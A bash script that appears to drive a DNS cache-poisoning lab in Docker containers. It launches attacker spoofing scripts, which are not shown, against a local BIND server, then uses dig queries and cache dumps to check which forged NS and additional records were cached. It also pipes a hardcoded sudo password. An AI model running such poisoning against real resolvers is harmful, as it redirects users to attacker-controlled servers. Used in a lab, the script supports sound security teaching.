#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
d() { printf 'dees\n' | $D docker exec -d "$@" 2>&1; }

echo "=== Task3：投毒 example.com 的 NS"
c seed-attacker pkill -f spoof_dns_task || true
c local-dns-server-10.9.0.53 rndc flush
d seed-attacker python3 /volumes/spoof_dns_task3.py
sleep 2
echo "--- 用户触发"
c user-10.9.0.5 dig www.example.com +short
echo "--- 域内其它名字"
c user-10.9.0.5 dig mail.example.com +short
c user-10.9.0.5 dig ftp.example.com +short
echo "--- 缓存里的 NS"
c local-dns-server-10.9.0.53 rndc dumpdb -cache
c local-dns-server-10.9.0.53 grep -n -A2 "example.com" /var/cache/bind/dump.db | grep -E "NS|example.com" | head -8
c seed-attacker pkill -f spoof_dns_task || true

echo ""
echo "=== Task5：Additional 段哪些被缓存"
c local-dns-server-10.9.0.53 rndc flush
d seed-attacker python3 /volumes/spoof_dns_task5.py
sleep 2
c user-10.9.0.5 dig www.example.com +short
sleep 1
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- ns.attacker32.com（应被缓存）"
c local-dns-server-10.9.0.53 grep -n "ns.attacker32.com" /var/cache/bind/dump.db | head -3
echo "--- ns.example.net（应无）"
c local-dns-server-10.9.0.53 grep -c "ns.example.net" /var/cache/bind/dump.db
echo "--- facebook（应无）"
c local-dns-server-10.9.0.53 grep -c "facebook" /var/cache/bind/dump.db
c seed-attacker pkill -f spoof_dns_task || true
echo "=== DONE"
